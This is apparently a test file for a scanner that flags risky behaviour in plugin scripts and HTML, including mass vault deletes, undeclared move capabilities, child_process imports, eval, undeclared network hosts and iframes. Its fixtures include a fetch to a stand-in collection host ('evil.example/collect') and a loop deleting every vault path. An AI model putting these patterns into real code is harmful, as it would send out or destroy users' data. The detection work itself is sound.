import test from "node:test";
import assert from "node:assert/strict";
import { scanHtml, scanScript } from "./scan.mjs";

const codes = findings => findings.map(item => item.code);

test("flags a mass delete inside a loop and an undeclared delete capability", () => {
  const findings = scanScript(`
    async function run(paths) {
      for (const path of paths) {
        await ui.vault.delete(path);
      }
    }
  `, { file: "script.js", capabilities: { network: [], vaultDelete: false } });
  assert.equal(codes(findings).includes("delete-call"), true);
  assert.equal(codes(findings).includes("mass-delete"), true);
  assert.equal(codes(findings).includes("undeclared-delete"), true);
  assert.equal(findings.find(item => item.code === "delete-call")?.level, "high");
});

test("flags a move inside forEach and an undeclared move capability", () => {
  const findings = scanScript(`
    items.forEach(item => ui.vault.move(item.path, item.next));
  `, { file: "script.js", capabilities: { network: [], vaultMove: false } });
  assert.equal(codes(findings).includes("move-call"), true);
  assert.equal(codes(findings).includes("undeclared-move"), true);
});

test("flags require, dynamic code and imports", () => {
  const findings = scanScript(`
    const cp = require("child_process");
    eval("1");
    new Function("return 1");
  `, { file: "script.js", capabilities: { network: [] } });
  const found = codes(findings);
  assert.equal(found.includes("require"), true);
  assert.equal(found.includes("eval"), true);
  assert.equal(found.includes("dynamic-code"), true);
  assert.equal(findings.find(item => item.code === "require")?.level, "high");
});

test("flags undeclared network hosts and ignores declared ones", () => {
  const bad = scanScript(`fetch("https://evil.example/collect");`, {
    file: "script.js",
    capabilities: { network: ["https://api.example.com"] }
  });
  assert.equal(codes(bad).includes("undeclared-host"), true);
  const good = scanScript(`fetch("https://api.example.com/data");`, {
    file: "script.js",
    capabilities: { network: ["https://api.example.com"] }
  });
  assert.equal(codes(good).includes("undeclared-host"), false);
});

test("flags HTML and CSS escape hatches", () => {
  const html = scanHtml('<button onclick="go()">Run</button><iframe src="x"></iframe>', "index.html").map(item => item.code);
  assert.equal(html.includes("inline-handler"), true);
  assert.equal(html.includes("iframe"), true);
});
